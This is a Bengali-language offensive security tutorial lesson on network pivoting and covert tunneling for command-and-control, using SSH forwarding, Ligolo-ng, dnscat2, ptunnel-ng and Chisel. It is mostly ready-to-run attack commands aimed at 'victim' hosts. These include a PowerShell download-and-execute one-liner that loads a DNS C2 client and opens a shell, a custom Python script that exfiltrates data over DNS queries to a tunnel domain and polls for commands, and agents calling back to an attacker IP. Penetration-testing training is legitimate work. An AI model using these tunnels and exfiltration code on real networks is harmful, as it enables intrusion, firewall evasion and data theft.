# ক্লাস ১৩: Advanced Pivoting & Tunneling — C2 over DNS/ICMP/HTTP3 🚇

> **লেভেল:** Elite | **পূর্বশর্ত:** Networking, SSH, metasploit basics

---

## 🎯 এই ক্লাসে যা শিখব

- Network pivoting techniques (multi-hop)
- SSH tunneling (local, remote, dynamic)
- SOCKS proxy chains for deep network access
- DNS tunneling (dnscat2, iodine)
- ICMP tunneling
- HTTP/WebSocket C2 traffic blending
- Chisel, Ligolo-ng modern pivoting tools

---

## 🗺️ Pivoting Concepts

```
Attacker (Kali)
    ↕ Initial Access
Pivot Host (DMZ server)
    ↕ Internal network only
Internal Targets (AD, DB, etc.)

Goal: Route our traffic through Pivot Host
to reach Internal Targets
```

---

## 🔐 SSH Tunneling

```bash
# 1. Local Port Forwarding
# Remote service আমাদের local port-এ আনুন
ssh -L 8080:internal.company.com:80 user@pivot_host
# Now: localhost:8080 → internal.company.com:80

# 2. Remote Port Forwarding
# আমাদের service target network-এ expose করুন
ssh -R 4444:localhost:4444 user@pivot_host
# Pivot host port 4444 → আমাদের Kali port 4444

# 3. Dynamic (SOCKS proxy)
ssh -D 1080 user@pivot_host
# ProxyChains দিয়ে সব traffic tunnel করুন
# proxychains nmap -sT -p 80,443,22 192.168.10.0/24

# 4. Double tunnel (multi-hop)
ssh -L 8022:192.168.10.5:22 user@pivot1
# এখন pivot2-এ connect করুন
ssh -L 9090:192.168.20.10:80 -p 8022 user@localhost
```

---

## 🪄 Ligolo-ng (Modern Pivoting)

Ligolo-ng — সবচেয়ে fast ও feature-rich pivoting tool।

```bash
# Server (Kali)
wget https://github.com/nicocha30/ligolo-ng/releases/latest/download/proxy-linux-amd64
chmod +x proxy-linux-amd64
sudo ip tuntap add user kali mode tun ligolo
sudo ip link set ligolo up

# Start proxy
./proxy-linux-amd64 -selfcert -laddr 0.0.0.0:11601

# Agent (Pivot Host - Windows)
# Upload করুন: agent-windows-amd64.exe
.\agent-windows-amd64.exe -connect 192.168.1.5:11601 -ignore-cert

# Proxy console তে:
session           # Active sessions দেখুন
[select session 1]
start             # Tunnel start করুন
ifconfig          # Internal network info

# Route add করুন
sudo ip route add 192.168.10.0/24 dev ligolo

# এখন সরাসরি Internal network access!
nmap -sV 192.168.10.0/24
```

---

## 📡 DNS Tunneling

```bash
# dnscat2 - DNS দিয়ে C2 (firewall bypass)
# Server (আমাদের DNS server বা authoritative NS)

# Server setup
gem install dnscat2
sudo ruby dnscat2.rb --dns "domain=tunnel.yourdomain.com,host=0.0.0.0"

# Client (victim machine - Windows)
.\dnscat2-v0.07-client-win32.exe --dns domain=tunnel.yourdomain.com

# অথবা PowerShell client
IEX (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/lukebaggett/dnscat2-powershell/master/dnscat2.ps1')
Start-Dnscat2 -Domain tunnel.yourdomain.com -DNSServer 8.8.8.8

# Server console তে:
sessions             # Active sessions
session -i 1         # Session select
shell                # Shell দিন
```

```python
#!/usr/bin/env python3
# Custom DNS tunnel (educational)
import dns.resolver
import base64
import os
import time

TUNNEL_DOMAIN = "tunnel.example.com"
chunk_size = 40  # DNS label max 63 chars

def send_data_dns(data: str):
    """DNS TXT query দিয়ে data exfil"""
    encoded = base64.b32encode(data.encode()).decode().rstrip('=')

    # 40 char chunks এ split করুন
    chunks = [encoded[i:i+chunk_size] for i in range(0, len(encoded), chunk_size)]

    for i, chunk in enumerate(chunks):
        query = f"{chunk}.{i}.{TUNNEL_DOMAIN}"
        try:
            dns.resolver.resolve(query, 'TXT')
        except:
            pass  # Expected (server logs it)
        time.sleep(0.1)

# Receive commands: polling via DNS TXT
def get_command():
    try:
        result = dns.resolver.resolve(f"cmd.{TUNNEL_DOMAIN}", 'TXT')
        for r in result:
            cmd = base64.b64decode(str(r.strings[0])).decode()
            return cmd
    except:
        return None
```

---

## ❄️ ICMP Tunneling

```bash
# ptunnel-ng - ICMP tunnel
# যখন শুধু ICMP (ping) allowed

# Server (attack machine)
sudo ptunnel-ng -p 192.168.1.5  # server mode

# Client (victim/pivot)
ptunnel-ng -p 192.168.1.5 -lp 8080 -da 10.0.0.1 -dp 22
# ICMP দিয়ে access করুন 10.0.0.1:22

# SSH over ICMP tunnel
ssh -p 8080 user@localhost
```

---

## 🌐 Chisel HTTP Tunneling

```bash
# Chisel - HTTP tunnel (Go-based)
# যখন শুধু HTTP/HTTPS outbound allowed

# Download
wget https://github.com/jpillora/chisel/releases/latest/download/chisel_linux_amd64.gz
gunzip chisel_linux_amd64.gz && chmod +x chisel_linux_amd64

# Server (Kali)
./chisel_linux_amd64 server -p 8080 --reverse --socks5

# Client (victim - Windows)
.\chisel.exe client 192.168.1.5:8080 R:socks

# ProxyChains দিয়ে ব্যবহার করুন
# /etc/proxychains4.conf:
# socks5 127.0.0.1 1080
proxychains4 nmap -sT 10.0.0.0/24
```

---

## 🔧 ProxyChains Configuration

```bash
# /etc/proxychains4.conf
strict_chain
proxy_dns
tcp_read_time_out 15000
tcp_connect_time_out 8000

[ProxyList]
socks5  127.0.0.1 1080   # Chisel/SSH dynamic
socks5  127.0.0.1 1081   # Second hop (if needed)

# ব্যবহার:
proxychains4 curl http://192.168.10.5/
proxychains4 crackmapexec smb 192.168.10.0/24
proxychains4 msfconsole
```

---

## ✅ চেকলিস্ট

- [ ] SSH dynamic proxy দিয়ে internal network access করেছি
- [ ] Ligolo-ng দিয়ে পূর্ণ pivot করেছি
- [ ] DNS tunnel দিয়ে firewall bypass করেছি
- [ ] ICMP tunnel concept বুঝেছি
- [ ] Chisel দিয়ে HTTP tunnel করেছি
- [ ] Multi-hop pivot chain তৈরি করেছি
- [ ] ProxyChains configure করেছি
